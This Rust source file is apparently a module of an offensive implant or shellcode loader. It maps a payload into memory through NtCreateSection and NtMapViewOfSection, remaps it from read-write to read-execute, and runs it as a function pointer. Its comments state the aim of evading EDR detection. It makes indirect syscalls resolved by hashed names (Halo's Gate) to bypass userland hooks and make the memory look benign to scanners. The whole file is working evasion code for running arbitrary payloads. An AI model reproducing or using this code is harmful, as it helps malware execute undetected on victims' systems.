//! Section mapping — alternative to NtAllocateVirtualMemory for memory allocation.
//!
//! NtAllocateVirtualMemory is one of the most heavily hooked APIs. EDR products
//! instrument it to detect RWX or RW→RX transitions on MEM_PRIVATE regions.
//!
//! Section mapping uses a different path:
//!   1. NtCreateSection — create a section object backed by the pagefile
//!   2. NtMapViewOfSection — map it into our process as RW
//!   3. Write payload into the mapped region
//!   4. NtUnmapViewOfSection — unmap the RW view
//!   5. NtMapViewOfSection — remap as RX
//!
//! The result is MEM_MAPPED memory (not MEM_PRIVATE), which many EDRs treat
//! as benign because it looks like a file mapping. The protection transition
//! happens between two separate mappings rather than an in-place VirtualProtect,
//! which avoids another common detection hook.
//!
//! All Nt* calls go through our indirect syscall mechanism to bypass userland hooks.

use core::ffi::c_void;
use super::api_resolve;
use super::syscalls;

// Function hashes for the syscalls we need
const NT_CREATE_SECTION_HASH: u32 = api_resolve::djb2(b"NtCreateSection");
const NT_MAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtMapViewOfSection");
const NT_UNMAP_VIEW_HASH: u32 = api_resolve::djb2(b"NtUnmapViewOfSection");
const NT_CLOSE_HASH: u32 = api_resolve::djb2(b"NtClose");

// NT constants
const SECTION_ALL_ACCESS: u32 = 0x000F001F;
const PAGE_READWRITE: u32 = 0x04;
const PAGE_EXECUTE_READ: u32 = 0x20;
const SEC_COMMIT: u32 = 0x08000000;

/// A mapped section that can hold executable payloads.
/// Appears as MEM_MAPPED in memory — benign to most scanners.
pub struct MappedSection {
    section_handle: *mut c_void,
    base_address: *mut c_void,
    size: usize,
}

impl MappedSection {
    /// Allocate a section-mapped memory region for a payload.
    ///
    /// Flow: NtCreateSection → NtMapViewOfSection(RW) → write → unmap → remap(RX)
    ///
    /// Returns None if any syscall fails.
    pub fn new(payload: &[u8]) -> Option<Self> {
        unsafe {
            // Resolve all four syscalls via Halo's Gate
            let sc_create = syscalls::resolve_syscall(NT_CREATE_SECTION_HASH)?;
            let sc_map = syscalls::resolve_syscall(NT_MAP_VIEW_HASH)?;
            let sc_unmap = syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH)?;
            let sc_close = syscalls::resolve_syscall(NT_CLOSE_HASH)?;

            // Round up to page boundary
            let size = ((payload.len() + 0xFFF) & !0xFFF) as u64;

            // ── Step 1: NtCreateSection ──────────────────────────────
            let mut section_handle: *mut c_void = core::ptr::null_mut();
            let mut section_size: u64 = size;

            let status = syscalls::indirect_syscall_7(
                &sc_create,
                &mut section_handle as *mut _ as usize,     // SectionHandle
                SECTION_ALL_ACCESS as usize,                // DesiredAccess
                0,                                          // ObjectAttributes (NULL)
                &mut section_size as *mut _ as usize,       // MaximumSize
                PAGE_READWRITE as usize,                    // SectionPageProtection
                SEC_COMMIT as usize,                        // AllocationAttributes
                0,                                          // FileHandle (NULL = pagefile)
            );

            if status != 0 || section_handle.is_null() {
                return None;
            }

            // ── Step 2: Map as RW ────────────────────────────────────
            let mut base_address: *mut c_void = core::ptr::null_mut();
            let mut view_size: u64 = 0;
            let current_process = -1isize as usize; // NtCurrentProcess()

            let status = syscalls::indirect_syscall_10(
                &sc_map,
                section_handle as usize,                    // SectionHandle
                current_process,                            // ProcessHandle
                &mut base_address as *mut _ as usize,       // BaseAddress
                0,                                          // ZeroBits
                0,                                          // CommitSize
                0,                                          // SectionOffset (NULL)
                &mut view_size as *mut _ as usize,          // ViewSize
                2,                                          // InheritDisposition = ViewUnmap
                0,                                          // AllocationType
                PAGE_READWRITE as usize,                    // Win32Protect
            );

            if status != 0 || base_address.is_null() {
                syscalls::nt_close(&sc_close, section_handle as isize);
                return None;
            }

            // ── Step 3: Write payload ────────────────────────────────
            core::ptr::copy_nonoverlapping(
                payload.as_ptr(),
                base_address as *mut u8,
                payload.len(),
            );

            // ── Step 4: Unmap the RW view ────────────────────────────
            let status = syscalls::indirect_syscall_4(
                &sc_unmap,
                current_process,
                base_address as usize,
                0,
                0,
            );

            if status != 0 {
                syscalls::nt_close(&sc_close, section_handle as isize);
                return None;
            }

            // ── Step 5: Remap as RX ──────────────────────────────────
            base_address = core::ptr::null_mut();
            view_size = 0;

            let status = syscalls::indirect_syscall_10(
                &sc_map,
                section_handle as usize,
                current_process,
                &mut base_address as *mut _ as usize,
                0,
                0,
                0,
                &mut view_size as *mut _ as usize,
                2,  // ViewUnmap
                0,
                PAGE_EXECUTE_READ as usize,
            );

            if status != 0 || base_address.is_null() {
                syscalls::nt_close(&sc_close, section_handle as isize);
                return None;
            }

            Some(MappedSection {
                section_handle,
                base_address,
                size: size as usize,
            })
        }
    }

    pub fn as_ptr(&self) -> *const c_void {
        self.base_address
    }

    pub fn len(&self) -> usize {
        self.size
    }

    /// Execute the mapped payload as a function pointer.
    pub unsafe fn execute(&self) -> u32 {
        let func: unsafe extern "system" fn() -> u32 = core::mem::transmute(self.base_address);
        func()
    }
}

impl Drop for MappedSection {
    fn drop(&mut self) {
        unsafe {
            let current_process = -1isize as usize;

            if let Some(sc_unmap) = syscalls::resolve_syscall(NT_UNMAP_VIEW_HASH) {
                syscalls::indirect_syscall_4(
                    &sc_unmap,
                    current_process,
                    self.base_address as usize,
                    0,
                    0,
                );
            }

            if let Some(sc_close) = syscalls::resolve_syscall(NT_CLOSE_HASH) {
                syscalls::nt_close(&sc_close, self.section_handle as isize);
            }
        }
    }
}
